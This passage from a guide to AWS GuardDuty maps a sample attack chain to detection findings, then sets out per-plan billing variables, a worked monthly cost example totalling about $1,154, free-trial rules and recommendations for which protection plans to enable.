      └─► EKS Protection: PrivilegeEscalation:Kubernetes/PrivilegedContainer

4. Attacker downloads customer data from S3
      └─► S3 Protection: Exfiltration:S3/AnomalousBehavior

5. Attacker drops a miner on a node
      └─► Malware Protection for EC2: Execution:Kubernetes/MaliciousFile

6. All of the above are linked
      └─► Extended Threat Detection: AttackSequence (Critical)
```

The more plans enabled, the more complete the attack story — and the more likely Extended Threat Detection can connect the dots.

---

## 14. Billing Variables — Complete Reference

| Component | Billing variable | Unit | US East example |
|---|---|---|---|
| Foundational | CloudTrail management events | Per million events | $4.00 |
| Foundational | VPC Flow Logs + DNS logs | Per GB (tiered) | $1.00 (first 500 GB) → $0.50 (next 2,000 GB) → $0.25 (after) |
| S3 Protection | S3 data events | Per million events (tiered) | $0.80 (first 500 M) → $0.40 (next 500 M) |
| EKS Protection | EKS audit log events | Per million events (tiered) | $1.60 (first 100 M) → $0.80 (next 100 M) |
| Runtime Monitoring | vCPUs monitored | Per vCPU per month (tiered, prorated) | $1.50 (first 500) → $0.75 (after) |
| RDS Protection | Provisioned vCPUs — login activity | Per vCPU per month | $1.00 |
| RDS Protection | Provisioned vCPUs — data activity | Per vCPU per month | $3.00 |
| RDS Protection | Aurora Serverless v2 | Per ACU per month | $0.25 |
| Lambda Protection | Lambda network activity logs | Per GB | $1.00 |
| AI Protection | AI service activity | See pricing page | — |
| Malware – EC2 | EBS data scanned | Per GB | $0.03 (+ EBS snapshot cost) |
| Malware – S3 | Data scanned | Per GB | $0.09 |
| Malware – S3 | Objects evaluated | Per 1,000 objects | $0.215 (+ S3 API cost) |
| Malware – Backup | Backup data scanned | Per GB | $0.05 (+ Backup storage) |
| Extended Threat Detection | — | — | No charge |

### What drives each bill up

| Plan | Cost goes up when… |
|---|---|
| Foundational | Many automated API calls, heavy EC2 traffic, chatty DNS (microservices) |
| S3 Protection | Analytics/ETL jobs, log buckets, many small objects |
| EKS Protection | Large clusters, many controllers/operators, frequent deployments |
| Runtime Monitoring | More/bigger nodes and instances (vCPUs) |
| RDS Protection | Larger instances (more vCPUs), more ACUs |
| Lambda Protection | High-traffic functions making many network calls |
| Malware – EC2 | Many suspicious findings on large volumes, frequent on-demand scans |
| Malware – S3 | High upload volume, many small files |
| Malware – Backup | Large/frequent backups being scanned |

---

## 15. Worked Cost Example

> Illustrative only, using the US East example prices above, for **one account, one Region, one month**. Real cost depends on Region and actual usage — use the GuardDuty **Usage** page during the trial.

**Environment:**
- 10 million CloudTrail management events
- 300 GB of VPC Flow Logs + DNS logs
- 600 million S3 data events
- EKS: 50 million audit events; 20 nodes × 4 vCPU under Runtime Monitoring
- 2 RDS instances × 8 vCPU (login activity only)
- 20 GB of Lambda network logs
- Malware EC2: 3 automatic scans of 100 GB each
- Malware S3: 200,000 uploads totalling 400 GB
- Malware Backup: 1,000 GB scanned

| Item | Calculation | Cost |
|---|---|---|
| CloudTrail mgmt events | 10 M × $4.00 | $40.00 |
| Flow + DNS logs | 300 GB × $1.00 | $300.00 |
| S3 Protection | 500 M × $0.80 + 100 M × $0.40 | $440.00 |
| EKS Protection | 50 M × $1.60 | $80.00 |
| Runtime Monitoring | 80 vCPU × $1.50 | $120.00 |
| RDS Protection | 16 vCPU × $1.00 | $16.00 |
| Lambda Protection | 20 GB × $1.00 | $20.00 |
| Malware – EC2 | 300 GB × $0.03 | $9.00 (+ snapshot cost) |
| Malware – S3 (data) | 400 GB × $0.09 | $36.00 |
| Malware – S3 (objects) | 200 × $0.215 | $43.00 (+ S3 API cost) |
| Malware – Backup | 1,000 GB × $0.05 | $50.00 |
| **Total (approx.)** | | **$1,154.00 / month** |

**What this example shows:**
- **S3 Protection** and **flow/DNS logs** are often the biggest items — check them first when optimising.
- **Malware Protection for EC2** is cheap because it only scans when there's a suspicious finding.
- **Malware Protection for S3** cost is split between data size and object count; many small files raise the object charge.

---

## 16. Free Trial Rules

| Item | Trial / free tier |
|---|---|
| New GuardDuty account | 30 days, per account per Region; all plans except Runtime Monitoring auto-enabled |
| Plan newly enabled by an existing account | Trial for that plan |
| Malware Protection for EC2 (GuardDuty-initiated) | Included in trial |
| On-demand malware scans | **No trial** |
| Malware Protection for S3 | Free tier: 1,000 requests + 1 GB per month (not the on-demand scan API) |
| Malware Protection for AWS Backup | **No trial, no free tier** |
| Extended Threat Detection | Always free |

**Tip:** During the trial, open **GuardDuty → Usage** — it shows the estimated monthly cost per plan and per account so you can decide what to keep before billing starts.

---

## 17. Which Plans to Enable

| Your environment | Enable |
|---|---|
| Any production account | Foundational + **S3 Protection** + **Malware Protection for EC2** |
| Uses EKS | + **EKS Protection** + **Runtime Monitoring (EKS)** |
| Uses ECS on Fargate | + **Runtime Monitoring (Fargate)** |
| Critical EC2 workloads (banking, healthcare, payments) | + **Runtime Monitoring (EC2)** |
| Uses RDS / Aurora | + **RDS Protection** (login activity) |
| Uses Lambda | + **Lambda Protection** |
| Accepts uploads from customers/partners | + **Malware Protection for S3** on upload buckets/prefixes |
| Uses AWS Backup for ransomware recovery | + **Malware Protection for AWS Backup** on critical recovery points |
| Uses Bedrock / SageMaker | + **AI Protection** |
| Dev/test accounts with tight budget | Foundational + S3 Protection; skip Runtime Monitoring; exclude non-critical resources from malware scans |

---

